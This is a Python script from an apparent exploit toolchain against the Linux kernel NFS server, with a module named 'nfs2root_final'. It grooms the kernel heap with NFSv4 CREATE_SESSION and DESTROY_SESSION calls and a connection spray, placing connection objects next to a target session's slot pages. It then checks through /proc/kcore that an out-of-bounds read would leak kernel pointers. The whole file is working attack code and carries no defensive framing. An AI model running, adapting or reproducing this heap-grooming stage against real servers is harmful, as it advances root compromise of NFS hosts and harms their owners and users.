#!/usr/bin/env python3
"""probe_recycle.py -- recycle freed kmalloc-96 slot pages as conn pages.

Mechanism: consecutive 42-slot pages are allocated in ascending physical
order (pcp bulk refill).  We build V (84 slots = 2 pages) then W1..Wn (84
slots each), so W1's first slab page is physically right after V's second
page.  Destroying Wn..W1 frees those slot slabs; SLUB discards empty slabs
beyond min_partial and the pages land on the per-cpu pcp list.  A large conn
spray then makes kmalloc-64 request fresh slabs, which pop those very pages.
The OOB read from V's last slot (DATALEN 4096) then sees conn records in the
page after V, and vote_conn_base can recover blob[0] from their xpt_user
cross-links.

usage: sudo python3 probe_recycle.py [host] [port] [W count] [conn count]
"""
import os
import struct
import sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import nfs2root_final as F                        # noqa: E402
from kcore import KCore                           # noqa: E402
from probe_adj import SE_SESSIONID, SE_SLOTS, scan            # noqa: E402
from probe_fresh import find_session, kc_conn_ok              # noqa: E402

OP_DESTROY = 44
VSLOTS = 42


def slabs(name):
    try:
        with open("/sys/kernel/slab/%s/slabs" % name) as fh:
            return int(fh.read().split()[0])
    except OSError:
        return -1


def main():
    try:
        import resource
        resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
    except Exception:
        pass
    host = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
    nw = int(sys.argv[3]) if len(sys.argv) > 3 else 24
    nconn = int(sys.argv[4]) if len(sys.argv) > 4 else 320

    nf = F.NFS(host, port)
    owner = b"recyc-" + os.urandom(6).hex().encode()
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(owner) + F.p32(0) + F.p32(0) + F.p32(0)]))
    st, ops = F.walk(r)
    clid = struct.unpack_from(">Q", r, ops[0][2])[0]
    r = nf.call(F.compound(b"", [F.create_session(clid, 1, F.CACHED, 1)]))
    st, ops = F.walk(r)
    carrier = r[ops[0][2]:ops[0][2] + 16]
    csa = [0]
    sq = [0]

    def new_session(sl):
        csa[0] += 1
        r = nf.call(F.compound(b"", [F.create_session(clid, csa[0], F.CACHED, sl)]))
        st, o = F.walk(r)
        if not o or o[0][1]:
            raise RuntimeError("CREATE_SESSION(%d) failed (%s)" % (sl, st))
        return r[o[0][2]:o[0][2] + 16]

    def destroy(sid):
        r = nf.call(F.compound(b"", [F.p32(OP_DESTROY) + sid]))
        return F.walk(r)[0]

    for _ in range(8):
        sq[0] += 1
        nf.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))

    # phase 1: exhaust the free kmalloc-64 objects so a later conn spray must
    # allocate fresh slabs (each CREATE_SESSION allocates exactly one conn)
    nd = int(os.environ.get("NG_DRAIN64", "4000"))
    s64 = slabs("kmalloc-64")
    for i in range(nd):
        new_session(1)
    print("[*] kmalloc-64 drain: %d sessions, slabs %d -> %d"
          % (nd, s64, slabs("kmalloc-64")))

    # align kmalloc-96 to a page boundary
    prev = slabs("kmalloc-96")
    for _ in range(3 * 42):
        new_session(1)
        cur = slabs("kmalloc-96")
        if cur > prev:
            break
        prev = cur
    for _ in range(41):
        new_session(1)
    print("[*] kmalloc-96 aligned (slabs=%d)" % slabs("kmalloc-96"))

    # burst: many fresh kmalloc-96 pages without frees -> pcp bulk refill, so
    # the next order-0 pops come back in ascending physical order
    nb = int(os.environ.get("NG_BURST", "400"))
    s96 = slabs("kmalloc-96")
    for _ in range(nb):
        new_session(VSLOTS)
    print("[*] burst: %d x %d-slot sessions (+%d kmalloc-96 slabs)"
          % (nb, VSLOTS, slabs("kmalloc-96") - s96))

    v = new_session(VSLOTS)
    ws = [new_session(VSLOTS) for _ in range(nw)]
    print("[*] V=%s + %d W sessions (%d kmalloc-96 slabs)"
          % (v.hex(), nw, slabs("kmalloc-96")))
    dst = [destroy(w) for w in reversed(ws)]
    print("[*] W destroy statuses: %s"
          % sorted(set("None" if x is None else hex(x) for x in dst)))
    print("[*] W destroyed: kmalloc-96 slabs=%d, kmalloc-64 slabs=%d"
          % (slabs("kmalloc-96"), slabs("kmalloc-64")))

    socks = []
    fails = 0
    for _ in range(nconn):
        try:
            s = F.NFS(host, port)
            sq[0] += 1
            rr = s.call(F.compound(b"", [F.sequence(carrier, sq[0], 0, 0)]))
            st, o = F.walk(rr)
            if st != 0 or not o or o[0][1]:
                s.s.close(); fails += 1
                if fails > 8:
                    break
                continue
            socks.append(s)
        except OSError:
            fails += 1
            if fails > 8:
                break
    print("[*] conn spray: %d live (%d kmalloc-64 slabs)"
          % (len(socks), slabs("kmalloc-64")))

    kc = KCore()
    sess, head, _ = find_session(kc, v)
    if sess is None:
        print("[!] V session not found"); return 3
    slots = [struct.unpack("<Q", kc.read(sess + SE_SLOTS + 8 * i, 8))[0]
             for i in range(VSLOTS)]
    pages = sorted(set(p & ~0xfff for p in slots))
    print("[*] V slots pages=%s conn=%#x" % (",".join("%#x" % p for p in pages), head))
    ok_any = False
    for p in pages:
        nxt = p + 0x1000
        raw = kc.read(nxt, 0x1000)
        n = sum(1 for o in range(0, 0x1000, 0x40) if kc_conn_ok(raw[o:o + 0x40]))
        nzs = sum(1 for b in raw if b)
        print("    page %#x+1 = %#x: %d conn-like, %d nonzero" % (p, nxt, n, nzs))
        ok_any = ok_any or n > 0
    last = max(pages)
    raw = kc.read(last + 0x1000, 0x1000)
    sample = [o for o in range(0, 0x1000, 0x40) if kc_conn_ok(raw[o:o + 0x40])]
    print("[*] last page+1 conn offsets: %s" % sample[:8])
    if ok_any:
        print("[+] recycled page after a V slot page now holds conns")
        return 0
    print("[!] no conns after the V slot pages")
    return 5


if __name__ == "__main__":
    sys.exit(main())
